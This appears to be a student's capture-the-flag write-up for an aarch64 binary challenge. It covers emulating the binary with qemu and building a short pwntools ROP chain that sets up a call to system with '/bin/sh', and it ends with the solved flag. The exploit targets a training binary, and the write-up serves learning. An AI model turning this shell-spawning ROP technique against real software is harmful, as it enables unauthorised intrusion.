![image](https://github.com/Curtico/cse4850-writeups/assets/31411535/b39c83f0-b87a-4133-9235-b364e8a02f8b)

## How do I run this thing

Unless you're using a current-gen Macbook or a Raspberry Pi, chances are you're solving this on a system with either `x86` or `amd64` architecture.  This was also true for me.  Thus, emulate an `aarch64` system using `qemu`.

![image](https://github.com/Curtico/cse4850-writeups/assets/31411535/51e66d62-9934-4a68-8296-48ef0cc523bf)

Unfortunately, no debugging can take place whether I try natively or in the `cyber_ops` container, since `gdb-multiarch` refuses to work in either environment.  So I pulled out my favorite binary exploit technique: guessing!

We can see the date displayed in the output of this program, so we can pretty much assume they're calling `system("/bin/date");`.  If you look closely, you'll also notice `/bin/sh` underneath the Def Leppard ascii art.  So our objective is clear.  Let's start building the exploit.

## Exploit

```py
chain = cyclic(40)
chain += p64(0x400854)
chain += p64(next(e.search(b'/bin/sh\n')))
chain += cyclic(16)
chain += p64(e.sym['system'])
```

After way too much guessing and playing around with the numbers, I came up with the above ROPchain.  Thanks to some help from Louie, I was able to figure out that my initial `cyclcic` padding was 8 bytes off.  The gadget used here at `0x400854` is a set of two instructions that will simultaneously populate `x0`, `x1`, `x29`, and `x30`.

![image](https://github.com/Curtico/cse4850-writeups/assets/31411535/6cfea3ee-b0b2-4cd4-a7e3-b3004b6080aa)

**flag{U_kn0w_you_G0t_1t}**
